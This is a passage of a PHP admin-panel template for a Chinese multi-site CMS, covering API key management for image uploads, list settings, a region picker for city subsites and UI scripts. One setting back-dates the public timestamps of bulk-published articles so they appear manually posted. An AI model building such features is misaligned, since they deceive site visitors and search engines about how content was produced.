      <?php if (isset($_GET['remark_saved'])): ?><div class="alert-ok">API Key 备注已保存。</div><?php endif; ?>
      <?php if (isset($_GET['key_del'])): ?><div class="alert-ok">该 API Key 已删除。</div><?php endif; ?>
      <?php if (isset($_GET['key_err'])): ?><div class="alert-err">API Key 生成失败，请检查数据库写入权限。</div><?php endif; ?>
      <?php
        $tcBase = rtrim((string)cms_base_url(), '/');
        $tcUploadUrl = $tcBase . '/api.php?action=upload';
        // 确保备注列存在（老站点升级后首次访问时自动补列）
        try {
            $__hasRm = false;
            foreach ($pdo->query("SHOW COLUMNS FROM api_keys")->fetchAll() as $__c) {
                if (($__c['Field'] ?? '') === 'remark') { $__hasRm = true; break; }
            }
            if (!$__hasRm) { $pdo->exec("ALTER TABLE api_keys ADD COLUMN remark VARCHAR(100) NOT NULL DEFAULT ''"); }
        } catch (Exception $e) {}
        $tcKeys = [];
        try { $tcKeys = $pdo->query('SELECT * FROM api_keys ORDER BY id DESC LIMIT 50')->fetchAll(); } catch (Exception $e) {}
      ?>
      <div class="card">
        <h3>兜客图床 · 接口地址</h3>
        <div class="hint" style="margin-bottom:12px">本页地址与密钥供「兜客AI插件 → 高级接口配置 → 存储接口配置 → 兜客图床」或任意图床客户端直接复制使用。上传写入本站素材库；图片直链与大小/格式限制由图床服务端按「AI 接口开放」页的设置执行。</div>
        <div class="field"><label class="f">图床上传接口地址（图床 API 地址）</label>
          <input type="text" value="<?php echo h($tcUploadUrl); ?>" readonly onclick="this.select()" style="font-family:monospace;font-size:12px">
          <div class="hint">插件端「图床 API 地址」填这个完整地址即可（程序会自动剥掉 <code>/api.php?action=upload</code> 再拼接）；也可填站点域名 <code><?php echo h($tcBase); ?></code>。</div></div>
        <div class="field"><label class="f">鉴权方式</label>
          <div class="hint" style="margin-top:0">请求头 <code>X-API-Token: 你的APIKey</code>（或 <code>Authorization: Bearer 你的APIKey</code>）；也可用 <code>?token=</code> 参数。API Key 用下方列表里的任意一条。</div></div>
      </div>
      <div class="card">
        <h3>API Key（图床上传鉴权用）</h3>
        <div class="hint" style="margin-bottom:10px">与「AI 接口开放」页共用同一份 Key 列表：同一条 Key 既能给图床上传用，也能给 MCP 推文用。可给每条 Key 填备注区分用途；删掉后使用它的客户端立即失效。</div>
        <table class="dk-fit"><thead><tr><th>ID</th><th>API Key</th><th>备注（用途）</th><th>状态</th><th>创建时间</th><th>操作</th></tr></thead><tbody>
        <?php if (!$tcKeys): ?>
          <tr><td colspan="6" style="text-align:center;color:#94a3b8;padding:18px">还没有 API Key，点下方按钮生成一个。</td></tr>
        <?php else: foreach ($tcKeys as $tk): ?>
          <tr>
            <td><?php echo intval($tk['id']); ?></td>
            <td><input type="text" readonly value="<?php echo h($tk['key_value']); ?>" onclick="this.select()" style="font-family:monospace;font-size:12px;width:260px"></td>
            <td>
              <form method="post" style="display:flex;gap:6px;align-items:center"><?php echo csrf_field(); ?>
                <input type="hidden" name="key_page" value="settings-tuchuang">
                <input type="hidden" name="remark_key_id" value="<?php echo intval($tk['id']); ?>">
                <input type="text" name="remark_text" value="<?php echo h((string)($tk['remark'] ?? '')); ?>" placeholder="如：插件图床 / 某客户" maxlength="100" style="font-size:12px;width:170px">
                <button class="btn btn-line btn-sm" name="api_key_remark_save" value="1">保存</button>
              </form>
            </td>
            <td><?php echo intval($tk['status']) === 1 ? '<span style="color:#16a34a;font-weight:600">启用</span>' : '<span style="color:#94a3b8">停用</span>'; ?></td>
            <td><?php echo h((string)$tk['created_at']); ?></td>
            <td style="white-space:nowrap">
              <form method="post" style="display:inline"><?php echo csrf_field(); ?>
                <input type="hidden" name="key_page" value="settings-tuchuang">
                <input type="hidden" name="mcp_key_id" value="<?php echo intval($tk['id']); ?>">
                <button class="btn btn-line btn-sm" style="color:#dc2626" name="mcp_key_del" value="1" onclick="return confirm('确定删除该 API Key？使用它的图床客户端与 AI Agent 将立即失效。')">删除</button>
              </form>
            </td>
          </tr>
        <?php endforeach; endif; ?>
        </tbody></table>
        <form method="post" style="margin-top:12px"><?php echo csrf_field(); ?>
          <input type="hidden" name="key_page" value="settings-tuchuang">
          <button class="btn btn-primary" name="mcp_key_new" value="1">生成 API Key</button>
        </form>
      </div>
      <div class="card" style="margin-bottom:16px">
        <h3>素材上传设置</h3>
        <div class="hint" style="margin-bottom:10px">限制图床上传的单张图片大小与允许格式，修改后立即对上传接口生效。此设置同时影响插件「存储接口配置 → 兜客图床」与任意图床客户端。</div>
        <form method="post" style="display:flex;gap:16px;flex-wrap:wrap;align-items:flex-end">
          <?php echo csrf_field(); ?>
          <div class="field" style="margin:0"><label class="f">单图大小上限（MB）</label>
            <input type="number" name="mat_max_size_mb" value="<?php echo intval(cms_setting('mat_max_size_mb', '10')); ?>" min="1" max="100" style="width:130px"></div>
          <div class="field" style="margin:0"><label class="f">允许后缀（逗号分隔）</label>
            <input type="text" name="mat_allowed_ext" value="<?php echo h(cms_setting('mat_allowed_ext', 'jpg,jpeg,png,gif,webp,bmp')); ?>" style="width:280px"></div>
          <button class="btn btn-primary" name="mat_upload_save" value="1">保存设置</button>
        </form>
      </div>
      <?php endif; ?>

      <?php if ($page === 'settings-sys' || $page === 'article-listset'): // v2026.09.22：列表设置独立子页（文章 → 列表设置） ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">设置已保存。</div><?php endif; ?>
      <div class="card">
        <h3>列表显示数量</h3>
        <div class="hint" style="margin-bottom:10px">控制前台各页面一次显示多少篇内容（范围 1~500）。前台只取标题与链接、不读正文，所以调大也不会拖慢打开速度。</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="limits_form" value="1">
          <div class="grid2">
            <div class="field"><label class="f">主站首页（篇）</label>
              <input type="number" name="limit_home" min="1" max="500" value="<?php echo intval(cms_limit('home')); ?>">
              <div class="hint">首页「最新文章」区块最多显示多少篇（默认 20）。</div></div>
            <div class="field"><label class="f">分站首页 / 站点页（篇）</label>
              <input type="number" name="limit_site" min="1" max="500" value="<?php echo intval(cms_limit('site')); ?>">
              <div class="hint">城市分站首页、绑定域名首页与站点页最多显示多少篇（默认 30）。</div></div>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">栏目页列表（篇）</label>
            <input type="number" name="limit_cat" min="1" max="500" value="<?php echo intval(cms_limit('cat')); ?>">
            <div class="hint">栏目列表页最多显示多少篇（默认 60）。</div></div>
          <button class="btn btn-primary" name="save_settings" value="1" style="margin-top:12px">保存设置</button>
        </form>
      </div>
      <div class="card">
        <h3>列表显示样式</h3>
        <div class="hint" style="margin-bottom:10px">控制前台文章列表（首页最新文章 / 分站站内文章 / 栏目列表页）的排版形态。所选样式对全站所有页面生效。</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="style_form" value="1">
          <div class="grid2">
            <?php
            $dkListStyles = [
                'classic'    => ['默认（标题+日期+摘要）', '每行一条：标题、发布日期，下方灰字摘要'],
                'text'       => ['纯文字标题', '只显示标题链接，最紧凑'],
                'img_left'   => ['左缩略图 + 右标题', '每行左侧 150×100 缩略图，右侧标题+日期+摘要'],
                'img_right'  => ['左标题 + 右缩略图', '与上一项镜像：标题在左、图在右'],
                'img_top'    => ['上图下标题', '大图在上、标题日期在下（卡片式）'],
                'date_left'  => ['左发布日期 + 右标题', '日期在左、标题在右（新闻站常见）'],
                'title_date' => ['左标题 + 右发布日期', '标题在左、日期靠右对齐'],
            ];
            $dkCurStyle = cms_setting('list_style', 'classic');
            if (!isset($dkListStyles[$dkCurStyle])) $dkCurStyle = 'classic';
            foreach ($dkListStyles as $lsk => $lsv): ?>
            <label style="display:flex;gap:8px;align-items:flex-start;padding:10px 12px;border:1px solid #e2e8f0;border-radius:10px;margin-bottom:8px;cursor:pointer">
              <input type="radio" name="list_style" value="<?php echo $lsk; ?>" <?php echo $dkCurStyle === $lsk ? 'checked' : ''; ?> style="margin-top:3px">
              <span><b style="font-size:14px"><?php echo h($lsv[0]); ?></b><br><span class="muted" style="font-size:12.5px"><?php echo h($lsv[1]); ?></span></span>
            </label>
            <?php endforeach; ?>
          </div>
          <?php $dkCurCols = intval(cms_setting('list_cols', '1')); if (!in_array($dkCurCols, [1, 2, 3], true)) $dkCurCols = 1; ?>
          <div style="margin-top:10px;padding-top:12px;border-top:1px dashed #e2e8f0;display:flex;gap:16px;align-items:center;flex-wrap:wrap">
            <b style="font-size:14px">排列方式：</b>
            <label style="display:inline-flex;gap:5px;align-items:center;cursor:pointer"><input type="radio" name="list_cols" value="1" <?php echo $dkCurCols === 1 ? 'checked' : ''; ?>> 一列（默认）</label>
            <label style="display:inline-flex;gap:5px;align-items:center;cursor:pointer"><input type="radio" name="list_cols" value="2" <?php echo $dkCurCols === 2 ? 'checked' : ''; ?>> 两列</label>
            <label style="display:inline-flex;gap:5px;align-items:center;cursor:pointer"><input type="radio" name="list_cols" value="3" <?php echo $dkCurCols === 3 ? 'checked' : ''; ?>> 三列</label>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1" style="margin-top:12px">保存样式</button>
        </form>
      </div>
      <?php endif; ?>

      <?php if ($page === 'settings-sys'): ?>
      <div class="card">
        <h3>发布时间节律（模拟人工）</h3>
        <div class="hint" style="margin-bottom:10px">
          插件发布文章仍是<strong>即时批量入库</strong>、不受频率限制；只是把每篇文章<strong>显示用的发布时间</strong>程序化错开，
          让前台看到的时间像人工一段一段发的。<strong>后台「文章管理」显示的是真实入库时间，节律只影响前台展示时间</strong>。规则：每篇新文章的显示时间 = 上一条时间往回错开 N 分钟（N 在下方区间内随机），
          最多回溯 24 小时，永不出现「未来时间」。两处都填 0 表示关闭节律、用真实当前时间。
        </div>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="pubtime_form" value="1">
          <div class="grid2">
            <div class="field"><label class="f">最小间隔（分钟）</label>
              <input type="number" name="pub_gap_min" min="0" max="720" value="<?php echo intval(cms_setting('pub_gap_min', '3')); ?>">
              <div class="hint">默认 3。填 0 且最大也为 0 时关闭节律。</div></div>
            <div class="field"><label class="f">最大间隔（分钟）</label>
              <input type="number" name="pub_gap_max" min="0" max="720" value="<?php echo intval(cms_setting('pub_gap_max', '20')); ?>">
              <div class="hint">默认 20。实际间隔在 [最小, 最大] 内随机取值。</div></div>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1" style="margin-top:12px">保存设置</button>
        </form>
      </div>
    <?php endif; ?>

    <?php
    // 兜底：非法 page / 只有分组没有落地页（如 page=stats）不再显示空白内容区
    $dkKnownPages = ['dashboard','profile','sites','sites-cities','sites-add','templates','categories','cat-add',
        'articles','article-edit','article-listset','products','product-edit','faqs','faq-edit','pages','page-edit',
        'materials','materials-groups','materials-add','talkhuashu','links','link-add','inquiry','leads',
        'complaints','friends','friend-add','friend-batch','stats','visits','crawlers','crawlers-ai',
        'settings','settings-home','settings-seo','settings-tdk','settings-lang','settings-mode','settings-prod',
        'settings-db','settings-sys','settings-wh','settings-mcp','settings-tuchuang','update',
        'dkai','cmshelp']; // v2026.12.24：兜客AI / 使用教程内嵌页也需登记，否则末尾会追加「找不到页面」兜底卡片
    if (!in_array($page, $dkKnownPages, true)): ?>
      <div class="card" style="text-align:center;padding:60px 20px">
        <div style="font-size:48px;margin-bottom:12px">🧭</div>
        <h3 style="margin:0 0 8px">找不到这个页面</h3>
        <p class="muted" style="margin:0 0 18px">页面参数可能已失效，请从左侧菜单重新选择。</p>
        <a class="btn btn-primary" href="admin.php?page=dashboard">返回概览</a>
      </div>
    <?php elseif ($page === 'stats'): ?>
      <div class="card" style="text-align:center;padding:60px 20px">
        <div style="font-size:48px;margin-bottom:12px">📊</div>
        <h3 style="margin:0 0 8px">网站访问统计</h3>
        <p class="muted" style="margin:0 0 20px">统计分为三类，请从下方入口查看：</p>
        <div style="display:flex;gap:12px;justify-content:center;flex-wrap:wrap">
          <a class="btn btn-line" href="admin.php?page=visits">真实访问记录</a>
          <a class="btn btn-line" href="admin.php?page=crawlers">搜索引擎爬虫日志</a>
          <a class="btn btn-line" href="admin.php?page=crawlers-ai">AI 来源爬虫日志</a>
        </div>
      </div>
    <?php endif; ?>
    </div>
  </div>
</div>

<div class="dk-modal" id="dkRegionModal"><div class="dk-modal-box">
  <h3>选择地区（勾选后按"组合方式"生成） <button type="button" class="x" onclick="document.getElementById('dkRegionModal').classList.remove('on')">×</button></h3>
  <div class="rg-cols">
    <div class="rg-col"><div class="rg-head"><label><input type="checkbox" id="rgAllProv"> 全选</label><b>省份</b></div><div class="rg-list" id="rgProv"></div></div>
    <div class="rg-col"><div class="rg-head"><label><input type="checkbox" id="rgAllCity"> 全选</label><b>城市</b></div><div class="rg-list" id="rgCity"></div></div>
    <div class="rg-col"><div class="rg-head"><label><input type="checkbox" id="rgAllDist"> 全选</label><b>区县</b></div><div class="rg-list" id="rgDist"></div></div>
  </div>
  <div class="rg-modes">
    <label><input type="radio" name="rgMode" value="prov"> 省份</label>
    <label><input type="radio" name="rgMode" value="city" checked> 城市</label>
    <label><input type="radio" name="rgMode" value="dist"> 区县</label>
    <label><input type="radio" name="rgMode" value="prov_city"> 省份+城市</label>
    <label><input type="radio" name="rgMode" value="city_dist"> 城市+区县</label>
    <label><input type="radio" name="rgMode" value="prov_city_dist"> 省份+城市+区县</label>
  </div>
  <div style="margin-top:14px;text-align:right">
    <button class="btn btn-line" onclick="document.getElementById('dkRegionModal').classList.remove('on')">取消</button>
    <button class="btn btn-primary" onclick="dkRegionApply()">确定填充</button>
  </div>
</div></div>

<script src="assets/regions.js"></script>
<script>
// v2026.09.19：站点搜索选择器（.dk-site-search 输入框 + 紧跟的 <select>）
// 站点上千时不把全部站点渲染进 select，改为输入关键词实时从服务端搜索（前 50 条）
(function(){
  function esc(s){ return String(s == null ? '' : s).replace(/[&<>"]/g, function(c){ return ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'})[c]; }); }
  function bind(){
    var inputs = document.querySelectorAll('.dk-site-search');
    Array.prototype.forEach.call(inputs, function(inp){
      if (inp.__dkBound) return;
      inp.__dkBound = true;
      var field = inp.parentNode;
      var sel = field ? field.querySelector('select') : null;
      if (!sel) return;
      var base = sel.innerHTML;
      var timer = null;
      inp.addEventListener('input', function(){
        var q = inp.value.trim();
        clearTimeout(timer);
        timer = setTimeout(function(){
          if (q === '') { sel.innerHTML = base; return; }
          fetch('admin.php?ajax=sites&q=' + encodeURIComponent(q), { credentials: 'same-origin' })
            .then(function(r){ return r.json(); })
            .then(function(list){
              var cur = sel.value, h = '';
              (list || []).forEach(function(s){
                h += '<option value="' + s.id + '"' + (String(s.id) === String(cur) ? ' selected' : '') + '>' + esc(s.name) + ' (#' + s.id + ')</option>';
              });
              if (h === '') h = '<option value="">未找到匹配站点</option>';
              sel.innerHTML = h;
            })
            .catch(function(){});
        }, 250);
      });
    });
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', bind); else bind();
})();
// v2026.09.19：素材批量操作辅助
function dkMatSelAll(cb){
  Array.prototype.forEach.call(document.querySelectorAll('input[name="mids[]"]'), function(c){ c.checked = cb.checked; });
  dkMatSelCount();
}
function dkMatSelCount(){
  var n = document.querySelectorAll('input[name="mids[]"]:checked').length;
  var el = document.getElementById('matSelInfo');
  if (el) el.textContent = '已选 ' + n + ' 张';
  return n;
}
function dkMatBulkConfirm(act){
  var n = dkMatSelCount();
  if (!n) { alert('请先勾选要操作的素材'); return false; }
  if (act === 'del') return confirm('确认删除选中的 ' + n + ' 张素材？不可恢复。');
  return confirm('确认把选中的 ' + n + ' 张素材移动到目标分组？');
}
function dkNavToggle(el){ el.parentNode.classList.toggle('open'); }
function dkTdkFocusEl(el){ window.__tdkFocus = el; }
function dkInsertTpl(t){
  // v2026.10.20：原实现 `if(!el || !el.value)` 把「模板框是空的」误判成「没聚焦过」，
  // 于是空模板框里点击变量会插到首页模板去；改为只按「是不是 seo_ 开头的模板框」判断。
  function isTpl(x){ return x && x.id && x.id.indexOf('seo_') === 0; }
  var el = window.__tdkFocus;
  if(!isTpl(el)) el = document.activeElement;
  if(!isTpl(el)) el = document.getElementById('seo_title_tpl');
  if(!el) return;
  var s = (typeof el.selectionStart === 'number') ? el.selectionStart : el.value.length;
  var e = (typeof el.selectionEnd === 'number') ? el.selectionEnd : el.value.length;
  var v = el.value;
  el.value = v.substring(0,s) + t + v.substring(e);
  el.focus();
  try { el.selectionStart = el.selectionEnd = s + t.length; } catch(err) {}
  // 高亮提示插到了哪个框
  el.style.transition = 'box-shadow .2s';
  el.style.boxShadow = '0 0 0 3px #bfdbfe';
  setTimeout(function(){ el.style.boxShadow = ''; }, 700);
}
function dkPreset(which){
  var map = {
    home: '{{area}}{{biz1}}{{type}}_{{area}}{{biz2}}/{{biz3}}/{{biz1}}{{type}}_{{brand}}服务{{area_path}}{{subs}}(更新时间：{{time_d}})',
    cat: '{{area}}{{title}}_{{biz1}}价格/{{biz2}}/{{biz1}}{{type}}_{{brand}}(更新时间：{{time_d}})',
    art: '{{title}}_{{area}}{{biz1}}_{{brand}}服务{{area_path}}(更新时间：{{time_d}})'
  };
  var el = document.getElementById(which==='home'?'seo_title_tpl':(which==='cat'?'seo_title_tpl_cat':'seo_title_tpl_art'));
  if(el){ el.value = map[which] || ''; }
}
function dkSelAll(cb){ Array.prototype.forEach.call(document.querySelectorAll('#siteTable input[name="ids[]"]'), function(c){ c.checked=cb.checked; }); }
function dkBatchDel(){
  var n=document.querySelectorAll('#siteTable input[name="ids[]"]:checked').length;
  if(!n){ alert('请先勾选要删除的分站'); return; }
  if(!confirm('确定删除选中的 '+n+' 个分站？此操作不可恢复！')) return;
  if(window.dkTaskBusy) window.dkTaskBusy('正在批量删除 '+n+' 个分站…');
  document.getElementById('delForm').submit();
}
function dkRegenSlugs(){
  // v2026.09.19：全量站点列表改为点击时按需拉取（站点页不再内联上百 KB 的 JSON）
  var btn = event && event.target;
  var old = btn ? btn.textContent : '';
  if (btn) { btn.disabled = true; btn.textContent = '正在读取站点…'; }
  fetch('admin.php?ajax=sites_all', { credentials: 'same-origin' })
    .then(function(r){ return r.json(); })
    .then(function(list){
      if (btn) { btn.disabled = false; btn.textContent = old; }
      var map = {}, c = 0;
      for (var i = 0; i < list.length; i++) {
        if (list[i].level === 'main') continue;
        var sl = window.pinyinSlug ? window.pinyinSlug(list[i].name) : '';
        if (sl) { map[list[i].id] = sl; c++; }
      }
      if(!c){ alert('没有需要转换的分站'); return; }
      if(!confirm('将把 '+c+' 个分站的路径名重新生成拼音（旧路径链接会失效，确定继续？）')) return;
      document.getElementById('slugMap').value=JSON.stringify(map);
      document.getElementById('regenForm').submit();
    })
    .catch(function(){
      if (btn) { btn.disabled = false; btn.textContent = old; }
      alert('读取站点列表失败，请刷新后重试');
    });
}
function dkJumpPage(max){
  var v = parseInt((document.getElementById('dkJump')||{}).value, 10);
  if(!v || v < 1 || v > max){ alert('请输入 1 - '+max+' 之间的页码'); return; }
  location.href = 'admin.php?page=sites&per=' + (window.DK_SITE_PER || 15) + '&sp=' + v + (window.DK_SITE_Q || '');
}
function dkCopy(){
  var btn=document.getElementById('dkCopyBtn');
  var txt=(document.getElementById('apikey')||{}).textContent||'';
  var done=function(ok){ btn.textContent=ok?'已复制':'复制失败'; setTimeout(function(){btn.textContent='复制';},1500); };
  if(navigator.clipboard&&navigator.clipboard.writeText){ navigator.clipboard.writeText(txt).then(function(){done(true);}).catch(function(){done(false);}); }
  else { try{var ta=document.createElement('textarea');ta.value=txt;document.body.appendChild(ta);ta.select();document.execCommand('copy');document.body.removeChild(ta);done(true);}catch(e){done(false);} }
}
/* ===== 地区选择器（可复用：分站 / 友链） ===== */
(function(){
  var D=window.KW_REGION_DATA||{}, provs=Object.keys(D);
  var cityProv={}, distCity={}, distProv={};
  provs.forEach(function(p){ Object.keys(D[p]).forEach(function(c){ cityProv[c]=p; (D[p][c]||[]).forEach(function(d){ distCity[d]=c; distProv[d]=p; }); }); });
  var selP={}, selC={}, selD={}, curProv='', curCity='', tgt='', outMode='name';
  function esc(t){ return String(t).replace(/[&<>"]/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c];}); }
  function bindAll(id, cls){ var el=document.getElementById(id); if(!el) return; el.onchange=function(){ var v=this.checked; Array.prototype.forEach.call(document.querySelectorAll(cls),function(cb){ if(cb.checked!==v){cb.checked=v;cb.onchange();} }); }; }
  // 级联选择（关键修复）：勾省=全选该省所有市/县；勾市=全选该市所有区县并自动勾上所属省；取消则逐级移除
  // 之前只在"当前展示列"里记录勾选，省市县全选时只有最后一个省的市县被记入，导致只建了第一个省的分站
  function setProv(p, on){
    if(on){ selP[p]=1; Object.keys(D[p]||{}).forEach(function(c){ selC[c]=1; (D[p][c]||[]).forEach(function(d){ selD[d]=1; }); }); }
    else { delete selP[p]; Object.keys(D[p]||{}).forEach(function(c){ if((cityProv[c]||'')===p){ delete selC[c]; (D[p][c]||[]).forEach(function(d){ if((distCity[d]||'')===c) delete selD[d]; }); } }); }
  }
  function setCity(c, on){
    var p=cityProv[c]||'';
    if(on){ selC[c]=1; if(p)selP[p]=1; ((D[p]||{})[c]||[]).forEach(function(d){ selD[d]=1; }); }
    else { delete selC[c]; ((D[p]||{})[c]||[]).forEach(function(d){ if((distCity[d]||'')===c) delete selD[d]; }); }
  }
  function setDist(d, on){
    var c=distCity[d]||'', p=distProv[d]||'';
    if(on){ selD[d]=1; if(c)selC[c]=1; if(p)selP[p]=1; }
    else { delete selD[d]; }
  }
  function renderProv(){
    var el=document.getElementById('rgProv'); if(!el) return;
    el.innerHTML=provs.map(function(p){return '<label class="rg-i"><input type="checkbox" class="rg-p" value="'+esc(p)+'"'+(selP[p]?' checked':'')+'> '+esc(p)+'</label>';}).join('');
    Array.prototype.forEach.call(el.querySelectorAll('.rg-p'),function(cb){cb.onchange=function(){ setProv(cb.value, cb.checked); curProv = cb.checked ? cb.value : (Object.keys(selP)[0]||''); renderCity(); };});
    bindAll('rgAllProv','.rg-p');
  }
  function renderCity(){
    var el=document.getElementById('rgCity'); if(!el) return;
    if(!curProv){el.innerHTML='<div class="rg-empty">请先勾选省份</div>';return;}
    el.innerHTML=Object.keys(D[curProv]||{}).map(function(c){return '<label class="rg-i"><input type="checkbox" class="rg-c" value="'+esc(c)+'"'+(selC[c]?' checked':'')+'> '+esc(c)+'</label>';}).join('');
    Array.prototype.forEach.call(el.querySelectorAll('.rg-c'),function(cb){cb.onchange=function(){ setCity(cb.value, cb.checked); curCity = cb.checked ? cb.value : (Object.keys(selC)[0]||''); renderDist(); };});
    bindAll('rgAllCity','.rg-c'); renderDist();
  }
  function renderDist(){
    var el=document.getElementById('rgDist'); if(!el) return;
    if(!curProv||!curCity){el.innerHTML='<div class="rg-empty">请先勾选城市</div>';return;}
    el.innerHTML=((D[curProv]||{})[curCity]||[]).map(function(d){return '<label class="rg-i"><input type="checkbox" class="rg-d" value="'+esc(d)+'"'+(selD[d]?' checked':'')+'> '+esc(d)+'</label>';}).join('');
    Array.prototype.forEach.call(el.querySelectorAll('.rg-d'),function(cb){cb.onchange=function(){ setDist(cb.value, cb.checked); };});
    bindAll('rgAllDist','.rg-d');
  }
  function pinyinSlug(name){
    // 全拼：省/市/县各段之间用「-」分隔，段内连续（如 湖北省 武汉市 洪山区 → hubeisheng-wuhanshi-hongshanqu）
    try{
      var parts=String(name||'').split(/\s+/).filter(Boolean);
      var out=parts.map(function(p){
        var arr=window.pinyinPro.pinyin(p,{toneType:'none',type:'array'});
        return arr.join('').replace(/[^a-zA-Z0-9]/g,'').toLowerCase();
      }).filter(Boolean);
      return out.join('-');
    }catch(e){ return ''; }
  }
  window.pinyinSlug = pinyinSlug;
  window.dkRegionOpen=function(targetId, mode){ tgt=targetId; outMode=mode||'name'; renderProv(); renderCity(); renderDist(); document.getElementById('dkRegionModal').classList.add('on'); };
  window.dkRegionApply=function(){
    var mode=(document.querySelector('input[name=rgMode]:checked')||{}).value||'city';
    var lines=[], seen={};
    function add(name, slugName){
      name=(name||'').trim(); if(!name||seen[name]) return; seen[name]=1;
      var sl=pinyinSlug(slugName||name);
      lines.push((outMode==='slug'&&sl)?(name+','+sl):name);
    }
    if(mode==='prov') Object.keys(selP).forEach(function(p){ add(p,p); });
    else if(mode==='city') Object.keys(selC).forEach(function(c){ add(c,c); });
    else if(mode==='dist') Object.keys(selD).forEach(function(d){ add(d,d); });
    else if(mode==='prov_city') Object.keys(selC).forEach(function(c){ add((cityProv[c]||'')+' '+c, c); });
    else if(mode==='city_dist') Object.keys(selD).forEach(function(d){ add((distCity[d]||'')+' '+d, d); });
    else if(mode==='prov_city_dist') Object.keys(selD).forEach(function(d){ add((distProv[d]||'')+' '+(distCity[d]||'')+' '+d, d); });
    if(!lines.length){ alert('请先勾选地区'); return; }
    var el=document.getElementById(tgt); if(el) el.value=lines.join('\n');
    document.getElementById('dkRegionModal').classList.remove('on');
  };
})();
</script>
<!-- 全局图片灯箱：素材库列表「查看」与素材弹窗「放大」共用，页内弹层不跳新网页 -->
<script>
window.dkImgView=function(u){
  var v=document.getElementById('dkImgView');
  if(!v){
    v=document.createElement('div'); v.id='dkImgView'; v.className='dk-imgview';
    v.innerHTML='<button type="button" class="dk-imgview-x" title="关闭 (Esc)">✕</button><div style="position:absolute;top:16px;left:20px;z-index:2"><a href="javascript:;" style="display:inline-block;padding:8px 14px;border-radius:20px;background:rgba(255,255,255,.14);color:#fff;font-size:13px;font-weight:700;cursor:pointer;text-decoration:none" class="dk-imgview-copy">复制图片链接</a></div><img alt="">';
    v.querySelector('.dk-imgview-x').addEventListener('click',function(){ v.classList.remove('on'); });
    v.querySelector('.dk-imgview-copy').addEventListener('click',function(){ dkImgCopy(this.getAttribute('data-u'), this); });
    v.addEventListener('click',function(e){ if(e.target===v) v.classList.remove('on'); });
    document.addEventListener('keydown',function(e){ if(e.key==='Escape') v.classList.remove('on'); });
    document.body.appendChild(v);
  }
  v.querySelector('img').src=u;
  v.querySelector('.dk-imgview-copy').setAttribute('data-u', u);
  v.classList.add('on');
};
function dkImgCopy(u, btn){
  var done=function(ok){ if(btn){ var o=btn.textContent; btn.textContent=ok?'已复制':'复制失败'; setTimeout(function(){ btn.textContent=o; }, 1500); } };
  if(navigator.clipboard && navigator.clipboard.writeText){ navigator.clipboard.writeText(u).then(function(){ done(true); }).catch(function(){ dkCopyFallback(u, done); }); }
  else { dkCopyFallback(u, done); }
}
function dkCopyMat(u, btn){
  var done=function(ok){ if(btn){ var o=btn.textContent; btn.textContent=ok?'已复制':'复制失败'; setTimeout(function(){ btn.textContent=o; }, 1500); } };
  if(navigator.clipboard && navigator.clipboard.writeText){ navigator.clipboard.writeText(u).then(function(){ done(true); }).catch(function(){ dkCopyFallback(u, done); }); }
  else { dkCopyFallback(u, done); }
}
function dkCopyFallback(t, done){
  try{ var ta=document.createElement('textarea'); ta.value=t; ta.style.position='fixed'; ta.style.opacity='0'; ta.style.top='0'; document.body.appendChild(ta); ta.select(); var ok=document.execCommand('copy'); document.body.removeChild(ta); done(ok); }catch(e){ done(false); }
}
function dkJumpTo(inp, max, pre, suf){
  var v=parseInt(inp.value, 10);
  if(!v || v < 1 || v > max){ alert('请输入 1 - '+max+' 之间的页码'); inp.value = inp.defaultValue; return; }
  location.href = pre + v + suf;
}

/* ===== v1.11 全局批量操作进度感知 =====
   批量任务多为服务端同步处理，提交后浏览器等待响应期间页面看似"卡死"。
   统一在提交时显示全屏进度浮层（含已用时），页面跳转/刷新后自动消失。 */
(function(){
  var box = null, timer = null, started = 0;
  function ensure(){
    if (box) return box;
    box = document.createElement('div');
    box.id = 'dkTaskBusy';
    box.style.cssText = 'display:none;position:fixed;inset:0;z-index:99999;background:rgba(15,23,42,.55);backdrop-filter:blur(2px);align-items:center;justify-content:center';
    box.innerHTML = '<div style="background:#fff;border-radius:16px;padding:34px 44px;text-align:center;box-shadow:0 24px 60px rgba(0,0,0,.3);min-width:300px">'
      + '<div style="font-size:38px;margin-bottom:10px">⏳</div>'
      + '<div id="dkTaskBusyMsg" style="font-size:16px;font-weight:800;color:#0f172a;margin-bottom:6px">正在处理…</div>'
      + '<div id="dkTaskBusySub" style="font-size:13px;color:#64748b">请勿关闭或刷新页面，处理完成后将自动跳转</div>'
      + '<div style="margin-top:16px;height:5px;background:#eef2f7;border-radius:99px;overflow:hidden"><i style="display:block;height:100%;width:35%;background:linear-gradient(90deg,#1d4ed8,#2563eb);border-radius:99px;animation:dkBusyBar 1.2s ease-in-out infinite"></i></div>'
      + '<div id="dkTaskBusySec" style="font-size:12px;color:#94a3b8;margin-top:10px">已用时 0 秒</div></div>';
    if (!document.getElementById('dkBusyKeyframes')) {
      var st = document.createElement('style'); st.id = 'dkBusyKeyframes';
      st.textContent = '@keyframes dkBusyBar{0%{margin-left:-35%}100%{margin-left:100%}}';
      document.head.appendChild(st);
    }
    document.body.appendChild(box);
    return box;
  }
  window.dkTaskBusy = function(msg){
    try {
      ensure();
      document.getElementById('dkTaskBusyMsg').textContent = msg || '正在处理…';
      box.style.display = 'flex';
      started = Date.now();
      clearInterval(timer);
      timer = setInterval(function(){
        var s = Math.floor((Date.now() - started) / 1000);
        var el = document.getElementById('dkTaskBusySec');
        if (el) el.textContent = '已用时 ' + s + ' 秒' + (s > 30 ? '（数据较多时请耐心等待）' : '');
      }, 1000);
      // 兜底：8 分钟仍未跳转则提示可继续等待，避免误以为永久卡死
      setTimeout(function(){
        var sub = document.getElementById('dkTaskBusySub');
        if (sub && box.style.display === 'flex') sub.textContent = '处理时间较长，请继续等待；若长时间无响应可联系技术支持';
      }, 480000);
    } catch (e) {}
  };
